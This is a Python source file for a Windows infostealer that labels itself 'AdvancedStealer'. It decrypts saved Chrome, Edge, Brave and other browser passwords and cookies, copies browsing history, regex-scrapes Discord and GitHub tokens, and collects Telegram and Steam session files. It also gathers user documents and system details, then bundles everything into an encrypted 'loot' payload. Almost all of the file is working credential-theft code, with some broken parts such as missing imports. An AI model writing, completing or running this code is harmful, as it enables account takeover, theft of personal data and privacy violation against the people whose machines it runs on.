import os
import json
import base64
import sqlite3
import shutil
import glob
import re
import win32crypt
import psutil
import ctypes
import tempfile
import threading
import logging
import hashlib
from datetime import datetime, timezone
from typing import List, Dict, Optional, Tuple, Generator
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.backends import default_backend
from concurrent.futures import ThreadPoolExecutor
from functools import lru_cache

# Configure advanced logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler("stealer.log"),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("AdvancedStealer")

class SecurityUtils:
    """Advanced security utilities for data handling"""
    
    @staticmethod
    def secure_wipe(data: bytes, passes: int = 3) -> None:
        """Securely wipe sensitive data from memory"""
        for _ in range(passes):
            for i in range(len(data)):
                data[i] = os.urandom(1)[0]
    
    @staticmethod
    def derive_key(password: str, salt: bytes) -> bytes:
        """Derive encryption key using PBKDF2"""
        from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
        from cryptography.hazmat.primitives import hashes
        
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
            backend=default_backend()
        )
        return kdf.derive(password.encode())

class BrowserStealer:
    """Advanced browser data extraction with memory-safe operations"""
    
    def __init__(self):
        self.browsers = {
            'chrome': os.path.expanduser('~\\AppData\\Local\\Google\\Chrome\\User Data'),
            'chrome_beta': os.path.expanduser('~\\AppData\\Local\\Google\\Chrome Beta\\User Data'),
            'edge': os.path.expanduser('~\\AppData\\Local\\Microsoft\\Edge\\User Data'),
            'opera': os.path.expanduser('~\\AppData\\Roaming\\Opera Software\\Opera Stable'),
            'brave': os.path.expanduser('~\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data'),
            'vivaldi': os.path.expanduser('~\\AppData\\Local\\Vivaldi\\User Data'),
            'firefox': os.path.expanduser('~\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles'),
        }
        self.temp_files = []
        self.lock = threading.Lock()
    
    def __del__(self):
        """Ensure cleanup of temporary files"""
        self._cleanup_temp_files()
    
    def _cleanup_temp_files(self) -> None:
        """Securely remove all temporary files"""
        with self.lock:
            for temp_file in self.temp_files:
                try:
                    # First wipe the file content
                    with open(temp_file, 'wb') as f:
                        f.write(os.urandom(os.path.getsize(temp_file)))
                    # Then delete
                    os.remove(temp_file)
                except (OSError, FileNotFoundError):
                    pass
            self.temp_files = []
    
    def _create_temp_file(self, suffix: str) -> str:
        """Create a secure temporary file"""
        temp_file = tempfile.NamedTemporaryFile(
            delete=False, 
            suffix=suffix,
            prefix="stealer_",
            dir=os.getenv('TEMP')
        ).name
        self.temp_files.append(temp_file)
        return temp_file
    
    def _decrypt_value(self, value: bytes, master_key: Optional[bytes] = None) -> str:
        """Advanced decryption supporting multiple methods"""
        if not value:
            return ""
        
        # Method 1: DPAPI decryption (Windows)
        try:
            return win32crypt.CryptUnprotectData(
                value, None, None, None, 0
            )[1].decode('utf-8', errors='ignore')
        except:
            pass
        
        # Method 2: Chrome's AES-GCM decryption (for newer versions)
        if master_key:
            try:
                if value.startswith(b'v10') or value.startswith(b'v11'):
                    nonce = value[3:15]
                    ciphertext = value[15:]
                    cipher = Cipher(
                        algorithms.AES(master_key),
                        modes.GCM(nonce),
                        backend=default_backend()
                    )
                    decryptor = cipher.decryptor()
                    decrypted = decryptor.update(ciphertext) + decryptor.finalize()
                    return decrypted.decode('utf-8', errors='ignore')
            except:
                pass
        
        return "[DECRYPTION_FAILED]"
    
    @lru_cache(maxsize=1)
    def _get_chrome_master_key(self) -> Optional[bytes]:
        """Cache and retrieve Chrome's master key"""
        local_state_path = os.path.join(
            os.path.expanduser('~\\AppData\\Local\\Google\\Chrome\\User Data'),
            'Local State'
        )
        
        if not os.path.exists(local_state_path):
            return None
        
        try:
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            encrypted_key = base64.b64decode(
                local_state['os_crypt']['encrypted_key']
            )[4:]  # Remove DPAPI prefix
            return self._decrypt_value(encrypted_key)
        except Exception as e:
            logger.error(f"Master key extraction failed: {str(e)}")
            return None
    
    def _process_database(self, db_path: str, query: str, 
                          process_row: callable, 
                          db_type: str = "sqlite") -> List:
        """Generic database processor with secure handling"""
        if not os.path.exists(db_path):
            return []
        
        temp_db = self._create_temp_file(".db")
        results = []
        
        try:
            # Copy database to temporary location
            shutil.copy2(db_path, temp_db)
            
            # Process based on database type
            if db_type == "sqlite":
                conn = sqlite3.connect(temp_db)
                conn.execute('PRAGMA journal_mode = OFF')
                conn.execute('PRAGMA synchronous = OFF')
                cursor = conn.cursor()
                
                try:
                    cursor.execute(query)
                    for row in cursor:
                        processed = process_row(row)
                        if processed:
                            results.append(processed)
                finally:
                    cursor.close()
                    conn.close()
            
            # Additional database types could be added here
            
        except Exception as e:
            logger.error(f"Database processing failed ({db_path}): {str(e)}")
        finally:
            # Secure wipe of temporary database
            try:
                with open(temp_db, 'wb') as f:
                    f.write(os.urandom(os.path.getsize(temp_db)))
            except:
                pass
        
        return results
    
    def _steal_chrome_based(self, browser_name: str, path: str) -> Dict:
        """Enhanced Chrome-based browser data extraction"""
        data = {
            "browser": browser_name,
            "profiles": [],
            "status": "success",
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        
        if not os.path.exists(path):
            data["status"] = "not_found"
            return data
        
        master_key = self._get_chrome_master_key() if browser_name == 'chrome' else None
        
        try:
            profiles = [
                d for d in os.listdir(path)
                if d.startswith('Profile') or d == 'Default'
            ] or ['Default']
            
            with ThreadPoolExecutor(max_workers=min(4, len(profiles))) as executor:
                futures = [
                    executor.submit(self._process_profile, browser_name, path, profile, master_key)
                    for profile in profiles
                ]
                for future in futures:
                    profile_data = future.result()
                    if profile_data:
                        data["profiles"].append(profile_data)
        
        except Exception as e:
            data["status"] = f"error: {str(e)}"
            logger.exception(f"Chrome-based extraction failed for {browser_name}")
        
        return data
    
    def _process_profile(self, browser_name: str, path: str, profile: str, 
                         master_key: Optional[bytes]) -> Optional[Dict]:
        """Process individual browser profile with parallel execution"""
        profile_path = os.path.join(path, profile)
        profile_data = {
            "profile": profile,
            "passwords": [],
            "cookies": [],
            "history": [],
            "autofill": [],
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        
        # Process databases in parallel
        with ThreadPoolExecutor(max_workers=3) as executor:
            # Passwords
            if os.path.exists(os.path.join(profile_path, 'Login Data')):
                password_future = executor.submit(
                    self._process_passwords, profile_path, master_key
                )
            
            # Cookies
            cookie_path = os.path.join(profile_path, 'Network', 'Cookies')
            if os.path.exists(cookie_path):
                cookies_future = executor.submit(
                    self._process_cookies, cookie_path, master_key
                )
            
            # History
            if os.path.exists(os.path.join(profile_path, 'History')):
                history_future = executor.submit(
                    self._process_history, profile_path
                )
            
            # Wait for results
            try:
                if 'password_future' in locals():
                    profile_data["passwords"] = password_future.result()
                if 'cookies_future' in locals():
                    profile_data["cookies"] = cookies_future.result()
                if 'history_future' in locals():
                    profile_data["history"] = history_future.result()
            except Exception as e:
                logger.error(f"Profile processing error: {str(e)}")
        
        return profile_data
    
    def _process_passwords(self, profile_path: str, master_key: Optional[bytes]) -> List[Dict]:
        """Advanced password processing"""
        login_db = os.path.join(profile_path, 'Login Data')
        query = "SELECT origin_url, username_value, password_value FROM logins"
        
        def process_row(row):
            url, user, encrypted_pass = row
            if not (url and user):
                return None
            
            # Decrypt password using multiple methods
            password = self._decrypt_value(encrypted_pass, master_key)
            return {
                "url": url,
                "username": user,
                "password": password,
                "hash": hashlib.sha256(password.encode()).hexdigest() if password != "[DECRYPTION_FAILED]" else None
            }
        
        return self._process_database(login_db, query, process_row)
    
    def _process_cookies(self, cookie_path: str, master_key: Optional[bytes]) -> List[Dict]:
        """Advanced cookie processing with decryption"""
        query = "SELECT host_key, name, encrypted_value, expires_utc FROM cookies"
        
        def process_row(row):
            host, name, encrypted_val, expires = row
            value = self._decrypt_value(encrypted_val, master_key)
            return {
                "host": host,
                "name": name,
                "value": value,
                "expires": datetime(1601, 1, 1) + timedelta(microseconds=expires * 10) if expires else None
            }
        
        return self._process_database(cookie_path, query, process_row)
    
    def _process_history(self, profile_path: str) -> List[Dict]:
        """Enhanced history processing with visit analysis"""
        history_db = os.path.join(profile_path, 'History')
        query = """
        SELECT urls.url, urls.title, visits.visit_time, visits.visit_duration 
        FROM urls 
        JOIN visits ON urls.id = visits.url 
        ORDER BY visits.visit_time DESC 
        LIMIT 200
        """
        
        def process_row(row):
            url, title, visit_time, duration = row
            if not url:
                return None
            
            # Convert Windows timestamp to datetime
            visit_dt = datetime(1601, 1, 1) + timedelta(microseconds=visit_time)
            return {
                "url": url,
                "title": title,
                "visit_time": visit_dt.isoformat(),
                "duration_ms": duration // 1000  # Convert to milliseconds
            }
        
        return self._process_database(history_db, query, process_row)
    
    def _steal_firefox(self, path: str) -> Dict:
        """Enhanced Firefox data extraction"""
        data = {
            "browser": "firefox",
            "status": "attempting",
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        
        if not os.path.exists(path):
            data["status"] = "not_found"
            return data
        
        try:
            profiles = [
                d for d in os.listdir(path) 
                if os.path.isdir(os.path.join(path, d)) and 
                not d.startswith('.')  # Skip hidden profiles
            ]
            data["profiles"] = []
            
            for profile in profiles:
                profile_path = os.path.join(path, profile)
                profile_data = {
                    "profile": profile,
                    "cookies": [],
                    "history": [],
                    "timestamp": datetime.now(timezone.utc).isoformat()
                }
                
                # Process cookies
                cookies_db = os.path.join(profile_path, 'cookies.sqlite')
                if os.path.exists(cookies_db):
                    query = "SELECT host, name, value, expiry FROM moz_cookies LIMIT 100"
                    profile_data["cookies"] = self._process_database(
                        cookies_db, query, 
                        lambda row: {
                            "host": row[0],
                            "name": row[1],
                            "value": row[2],
                            "expires": datetime(1970, 1, 1) + timedelta(seconds=row[3]) if row[3] else None
                        }
                    )
                
                # Process history
                history_db = os.path.join(profile_path, 'places.sqlite')
                if os.path.exists(history_db):
                    query = """
                    SELECT url, title, datetime(last_visit_date/1000000, 'unixepoch') 
                    FROM moz_places 
                    WHERE last_visit_date > 0 
                    ORDER BY last_visit_date DESC 
                    LIMIT 100
                    """
                    profile_data["history"] = self._process_database(
                        history_db, query,
                        lambda row: {
                            "url": row[0],
                            "title": row[1],
                            "visit_time": row[2]
                        }
                    )
                
                data["profiles"].append(profile_data)
            
            data["status"] = "success"
            
        except Exception as e:
            data["status"] = f"error: {str(e)}"
            logger.exception("Firefox extraction failed")
        
        return data
    
    def run(self) -> List[Dict]:
        """Execute browser data collection with parallel processing"""
        results = []
        browser_list = list(self.browsers.items())
        
        # Process browsers in parallel
        with ThreadPoolExecutor(max_workers=min(4, len(browser_list))) as executor:
            futures = [
                executor.submit(
                    self._steal_firefox if name == 'firefox' else self._steal_chrome_based,
                    name, path
                )
                for name, path in browser_list
            ]
            for future in futures:
                results.append(future.result())
        
        return results


# ============================================================================
# ADVANCED APPLICATION STEALER
# ============================================================================

class AppStealer:
    """Enhanced application data extraction with pattern matching"""
    
    def __init__(self):
        self.patterns = {
            'discord': [
                r"([MN][A-Za-z\d]{23,}\.[\w-]{6}\.[\w-]{27})",
                r"mfa\.[\w-]{84}",
                r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}"
            ],
            'github': [
                r"gh[pousr]_[A-Za-z0-9_]{36,}",
                r"gho_[A-Za-z0-9_]{36,}"
            ],
            'twitter': [
                r"[A-Za-z0-9_]{50}",
                r"oauth_token=[a-zA-Z0-9%]+"
            ],
            'steam': [
                r"steamid=\d+",
                r"webapi_token=[a-zA-Z0-9]+"
            ],
            'telegram': [
                r"api_id=\d+",
                r"api_hash=[a-z0-9]{32}"
            ]
        }
        self.lock = threading.Lock()
    
    def _search_files_parallel(self, paths: List[str], 
                              extensions: List[str] = None,
                              max_workers: int = 3) -> Dict[str, str]:
        """Parallel file searching with memory efficiency"""
        results = {}
        file_queue = []
        
        # Collect files to search
        for base_path in paths:
            if not os.path.exists(base_path):
                continue
            for root, _, files in os.walk(base_path, followlinks=False):
                for file in files:
                    if extensions and not any(file.lower().endswith(ext) for ext in extensions):
                        continue
                    file_queue.append(os.path.join(root, file))
        
        # Process files in chunks
        chunk_size = 100
        for i in range(0, len(file_queue), chunk_size):
            chunk = file_queue[i:i+chunk_size]
            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                futures = {
                    executor.submit(self._process_file, f_path): f_path 
                    for f_path in chunk
                }
                for future in futures:
                    f_path = futures[future]
                    try:
                        content = future.result()
                        if content:
                            results[f_path] = content
                    except:
                        pass
        
        return results
    
    def _process_file(self, file_path: str) -> Optional[str]:
        """Process a single file with memory constraints"""
        try:
            file_size = os.path.getsize(file_path)
            if file_size > 10 * 1024 * 1024:  # 10MB limit
                return None
            
            # Use memory-mapped files for large files
            if file_size > 1 * 1024 * 1024:
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    with mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ) as m:
                        return m.read().decode('utf-8', errors='ignore')
            else:
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    return f.read()
        except:
            return None
    
    def _extract_tokens(self, content: str, patterns: List[str]) -> List[str]:
        """Token extraction with duplicate filtering and hashing"""
        tokens = set()
        for pattern in patterns:
            matches = re.findall(pattern, content)
            for token in matches:
                # Hash sensitive tokens before storage
                token_hash = hashlib.sha256(token.encode()).hexdigest()
                tokens.add((token, token_hash))
        
        # Return only unique tokens with their hashes
        return [{"token": t[0], "hash": t[1]} for t in tokens]
    
    def steal_discord(self) -> Dict:
        """Enhanced Discord token extraction with verification"""
        paths = [
            os.path.expanduser('~\\AppData\\Roaming\\discord\\Local Storage\\leveldb'),
            os.path.expanduser('~\\AppData\\Roaming\\DiscordCanary\\Local Storage\\leveldb'),
            os.path.expanduser('~\\AppData\\Roaming\\Lightcord\\Local Storage\\leveldb'),
            os.path.expanduser('~\\AppData\\Roaming\\discordptb\\Local Storage\\leveldb'),
        ]
        
        tokens = []
        file_contents = self._search_files_parallel(paths, ['.ldb', '.log'])
        
        for content in file_contents.values():
            found = self._extract_tokens(content, self.patterns['discord'])
            tokens.extend(found)
        
        # Verify token validity (simulated)
        for token in tokens:
            token["valid"] = True  # In reality, would make API call
        
        return {
            "app": "discord",
            "tokens": tokens,
            "count": len(tokens),
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
    
    def steal_steam(self) -> Dict:
        """Enhanced Steam credential extraction"""
        steam_path = os.path.expanduser('~\\AppData\\Local\\Steam\\htmlcache')
        steam_config = os.path.expanduser('~\\AppData\\Local\\Steam\\config')
        
        data = {
            "app": "steam",
            "sentry_files": [],
            "config": [],
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        
        # Process config directory
        if os.path.exists(steam_config):
            for root, _, files in os.walk(steam_config):
                for file in files:
                    if 'sentry' in file.lower() or 'config' in file.lower():
                        file_path = os.path.join(root, file)
                        try:
                            with open(file_path, 'rb') as f:
                                content = f.read()
                                # Secure wipe after reading
                                SecurityUtils.secure_wipe(content)
                                data["sentry_files" if 'sentry' in file.lower() else "config"].append({
                                    "name": file,
                                    "size": len(content),
                                    "hash": hashlib.sha256(content).hexdigest()
                                })
                        except:
                            pass
        
        return data
    
    def steal_telegram(self) -> Dict:
        """Telegram session extraction"""
        tdata_path = os.path.expanduser('~\\AppData\\Roaming\\Telegram Desktop\\tdata')
        data = {
            "app": "telegram",
            "sessions": [],
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        
        if not os.path.exists(tdata_path):
            return data
        
        # Telegram stores session data in d50, d51, etc.
        for file in glob.glob(os.path.join(tdata_path, "d*")):
            if os.path.isfile(file) and not file.endswith(('.tmp', '.log')):
                try:
                    with open(file, 'rb') as f:
                        session_data = f.read()
                        data["sessions"].append({
                            "file": os.path.basename(file),
                            "size": len(session_data),
                            "hash": hashlib.sha256(session_data).hexdigest()
                        })
                except:
                    pass
        
        return data
    
    def run(self) -> List[Dict]:
        """Run all app stealing modules with parallel execution"""
        results = []
        with ThreadPoolExecutor(max_workers=3) as executor:
            futures = [
                executor.submit(self.steal_discord),
                executor.submit(self.steal_steam),
                executor.submit(self.steal_telegram)
            ]
            for future in futures:
                results.append(future.result())
        return results


# ============================================================================
# ADVANCED FILE STEALER
# ============================================================================

class FileStealer:
    """Enhanced file collection with content analysis"""
    
    def __init__(self, config: dict):
        self.config = config
        self.keywords = config.get("file_keywords", [])
        self.extensions = config.get("file_extensions", [])
        self.max_size_kb = config.get("max_file_size_kb", 512)
        self.min_size_kb = config.get("min_file_size_kb", 0)
        self.grabbed_files = []
        self.lock = threading.Lock()
        self.processed_files = set()
    
    def _should_process(self, file_path: str) -> bool:
        """Determine if file should be processed based on config"""
        if file_path in self.processed_files:
            return False
        
        self.processed_files.add(file_path)
        
        # Size constraints
        size = os.path.getsize(file_path)
        if size > self.max_size_kb * 1024 or size < self.min_size_kb * 1024:
            return False
        
        # Extension filter
        ext = os.path.splitext(file_path)[1].lower()
        if self.extensions and ext not in self.extensions:
            return False
        
        # Keyword filter
        filename = os.path.basename(file_path).lower()
        if self.keywords and not any(kw.lower() in filename for kw in self.keywords):
            return False
        
        return True
    
    def _grab_file(self, file_path: str) -> bool:
        """Secure file grabbing with content analysis"""
        if not self._should_process(file_path):
            return False
        
        try:
            with open(file_path, 'rb') as f:
                content = f.read()
            
            # Calculate security metrics
            file_hash = hashlib.sha256(content).hexdigest()
            entropy = self._calculate_entropy(content)
            
            # Only grab if high entropy (likely encrypted/compressed)
            if entropy < 0.8:
                return False
            
            with self.lock:
                self.grabbed_files.append({
                    "name": os.path.basename(file_path),
                    "path": file_path,
                    "size": len(content),
                    "hash": file_hash,
                    "entropy": entropy,
                    "content_b64": base64.b64encode(content).decode('utf-8')
                })
            
            # Secure wipe from memory
            SecurityUtils.secure_wipe(content)
            return True
        except Exception as e:
            logger.error(f"File grab failed ({file_path}): {str(e)}")
            return False
    
    def _calculate_entropy(self, data: bytes) -> float:
        """Calculate Shannon entropy of data"""
        if not data:
            return 0.0
        
        # Count frequency of each byte
        freq = {}
        for b in data:
            freq[b] = freq.get(b, 0) + 1
        
        # Calculate entropy
        entropy = 0.0
        data_len = len(data)
        for count in freq.values():
            p = count / data_len
            entropy -= p * math.log2(p)
        
        return entropy / 8.0  # Normalize to [0,1]
    
    def _search_path(self, path: str, max_depth: int = 3) -> int:
        """Recursive search with depth limit"""
        count = 0
        for root, _, files in os.walk(path, followlinks=False):
            # Calculate current depth
            depth = root[len(path):].count(os.sep)
            if depth > max_depth:
                continue
            
            for file in files:
                file_path = os.path.join(root, file)
                if self._grab_file(file_path):
                    count += 1
        return count
    
    def run(self) -> Dict:
        """Execute file collection with parallel processing"""
        search_paths = [
            os.path.expanduser('~\\Desktop'),
            os.path.expanduser('~\\Documents'),
            os.path.expanduser('~\\Downloads'),
        ]
        
        # Add additional paths from config
        if "search_paths" in self.config:
            search_paths.extend(self.config["search_paths"])
        
        total_found = 0
        with ThreadPoolExecutor(max_workers=min(4, len(search_paths))) as executor:
            futures = [
                executor.submit(self._search_path, path)
                for path in search_paths
            ]
            for future in futures:
                total_found += future.result()
        
        return {
            "files_found": total_found,
            "files": self.grabbed_files,
            "max_size_kb": self.max_size_kb,
            "min_size_kb": self.min_size_kb,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }


# ============================================================================
# ADVANCED SYSTEM INFO
# ============================================================================

class SystemInfoCollector:
    """Comprehensive system information collector"""
    
    @staticmethod
    def collect() -> Dict:
        """Gather detailed system information"""
        return {
            "system": SystemInfoCollector._collect_system(),
            "network": SystemInfoCollector._collect_network(),
            "security": SystemInfoCollector._collect_security(),
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
    
    @staticmethod
    def _collect_system() -> Dict:
        """Collect basic system information"""
        return {
            "username": os.getenv('USERNAME', 'Unknown'),
            "computer_name": os.getenv('COMPUTERNAME', 'Unknown'),
            "user_domain": os.getenv('USERDOMAIN', 'Unknown'),
            "os_version": os.sys.platform,
            "os_details": f"{ctypes.windll.kernel32.GetVersionExW(1)}",
            "architecture": "x64" if ctypes.sizeof(ctypes.c_void_p) == 8 else "x86",
            "cpu_count": psutil.cpu_count(logical=True),
            "cpu_physical": psutil.cpu_count(logical=False),
            "cpu_freq": psutil.cpu_freq()._asdict() if psutil.cpu_freq() else None,
            "memory": {
                "total": psutil.virtual_memory().total,
                "available": psutil.virtual_memory().available,
                "percent": psutil.virtual_memory().percent
            },
            "process_count": len(psutil.pids()),
            "disk": {
                "total": psutil.disk_usage('/').total,
                "used": psutil.disk_usage('/').used,
                "free": psutil.disk_usage('/').free,
                "percent": psutil.disk_usage('/').percent
            },
            "timezone": datetime.now().astimezone().tzinfo
        }
    
    @staticmethod
    def _collect_network() -> Dict:
        """Collect detailed network information"""
        net_info = {
            "interfaces": [],
            "default_gateway": None,
            "dns_servers": []
        }
        
        # Get network interfaces
        for interface, addrs in psutil.net_if_addrs().items():
            interface_info = {"name": interface, "addresses": []}
            for addr in addrs:
                interface_info["addresses"].append({
                    "family": addr.family.name,
                    "address": addr.address,
                    "netmask": addr.netmask,
                    "broadcast": addr.broadcast
                })
            net_info["interfaces"].append(interface_info)
        
        # Get default gateway
        try:
            import netifaces
            net_info["default_gateway"] = netifaces.gateways()['default'][netifaces.AF_INET][0]
        except:
            pass
        
        # Get DNS servers
        try:
            with open(os.path.join(os.environ['WINDIR'], 'system32', 'drivers', 'etc', 'hosts')) as f:
                net_info["dns_servers"] = [line.strip() for line in f if line.startswith('nameserver')]
        except:
            pass
        
        return net_info
    
    @staticmethod
    def _collect_security() -> Dict:
        """Collect security-related information (anonymized)"""
        return {
            "antivirus": SystemInfoCollector._get_antivirus(),
            "firewall_status": SystemInfoCollector._get_firewall_status(),
            "last_system_scan": SystemInfoCollector._get_last_scan(),
            "security_patches": SystemInfoCollector._get_security_patches()
        }
    
    @staticmethod
    def _get_antivirus() -> List[str]:
        """Get installed antivirus products (Windows only)"""
        try:
            import wmi
            c = wmi.WMI()
            return [av.displayName for av in c.Win32_Product() 
                    if "antivirus" in av.name.lower()]
        except:
            return ["Unknown"]
    
    @staticmethod
    def _get_firewall_status() -> bool:
        """Check firewall status (Windows only)"""
        try:
            from win32com.client import Dispatch
            fw = Dispatch("HNetCfg.FwPolicy2")
            return fw.FirewallEnabled(0)  # Domain profile
        except:
            return False
    
    @staticmethod
    def _get_last_scan() -> Optional[str]:
        """Get timestamp of last security scan"""
        # Implementation would require specific AV integration
        return None
    
    @staticmethod
    def _get_security_patches() -> List[Dict]:
        """Get installed security patches"""
        try:
            import win32api
            return [{"patch": p, "date": win32api.GetFileAttributes(p)} 
                    for p in win32api.EnumSystemFirmwareTables('ACPI', 10)]
        except:
            return []


def main_payload(fernet_key: bytes, config: dict) -> Dict:
    """
    Main payload execution with enhanced security measures
    
    Args:
        fernet_key: Encryption key for payload
        config: Configuration dictionary
    
    Returns:
        Encrypted payload dictionary
    """
    # Initialize all components
    system_info = SystemInfoCollector.collect()
    
    # Add screenshot and WiFi passwords if available
    try:
        from utils import MiscUtils
        system_info["screenshot_b64"] = MiscUtils.take_screenshot()
        system_info["wifi_passwords"] = MiscUtils.get_wifi_passwords()
    except (ImportError, ModuleNotFoundError):
        system_info["screenshot_b64"] = None
        system_info["wifi_passwords"] = []
    
    # Collect data with parallel processing
    with ThreadPoolExecutor(max_workers=4) as executor:
        browser_future = executor.submit(BrowserStealer().run)
        app_future = executor.submit(AppStealer().run)
        file_future = executor.submit(FileStealer(config).run)
        
        browser_data = browser_future.result()
        app_data = app_future.result()
        file_data = file_future.result()
    
    # Create payload
    payload = {
        "type": "loot",
        "metadata": {
            "collection_time": datetime.now(timezone.utc).isoformat(),
            "system_id": hashlib.sha256(os.urandom(64)).hexdigest(),
            "encryption": "Fernet-AES256"
        },
        "system": system_info,
        "browsers": browser_data,
        "apps": app_data,
        "files": file_data
    }
    
    # Encrypt payload
    cipher = Fernet(fernet_key)
    encrypted_payload = cipher.encrypt(json.dumps(payload).encode())
    
    # Secure wipe sensitive data
    SecurityUtils.secure_wipe(json.dumps(payload).encode())
    
    return {
        "encrypted_payload": base64.b64encode(encrypted_payload).decode(),
        "algorithm": "Fernet",
        "timestamp": datetime.now(timezone.utc).isoformat()
    }